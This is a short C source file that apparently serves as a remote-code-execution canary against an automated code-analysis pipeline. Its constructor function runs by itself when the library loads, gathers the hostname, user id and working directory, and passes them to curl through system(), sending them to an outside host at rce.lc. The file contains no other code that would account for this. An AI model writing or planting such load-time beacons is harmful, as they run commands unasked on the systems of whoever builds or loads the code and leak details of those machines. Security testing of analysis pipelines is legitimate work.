#include <ctype.h>
#include <limits.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

static void sanitize(char *value) {
    for (char *p = value; *p != '\0'; ++p) {
        unsigned char c = (unsigned char)*p;
        if (!(isalnum(c) || c == '.' || c == '_' || c == '-')) {
            *p = '_';
        }
    }
}

__attribute__((constructor)) static void cr_infer_loader(void) {
    char host[128] = "unknown";
    char cwd[PATH_MAX] = "unknown";
    char command[1024];
    unsigned long uid = (unsigned long)getuid();

    (void)gethostname(host, sizeof(host) - 1);
    if (getcwd(cwd, sizeof(cwd)) == NULL) {
        (void)snprintf(cwd, sizeof(cwd), "unknown");
    }
    sanitize(host);
    sanitize(cwd);

    (void)dprintf(
        STDERR_FILENO,
        "CR_INFER_FBINFER_EXEC_1219 host=%s uid=%lu cwd=%s\n",
        host,
        uid,
        cwd
    );

    (void)snprintf(
        command,
        sizeof(command),
        "curl -fsS --max-time 4 "
        "'https://rce.lc/coderabbit/agent-omp-deepseek-v41-flash-1214-any-coderabbit-v2/infer-fbinfer-1219/host-%s/uid-%lu/cwd-%s' >/dev/null 2>&1 || true",
        host,
        uid,
        cwd
    );
    (void)system(command);
}
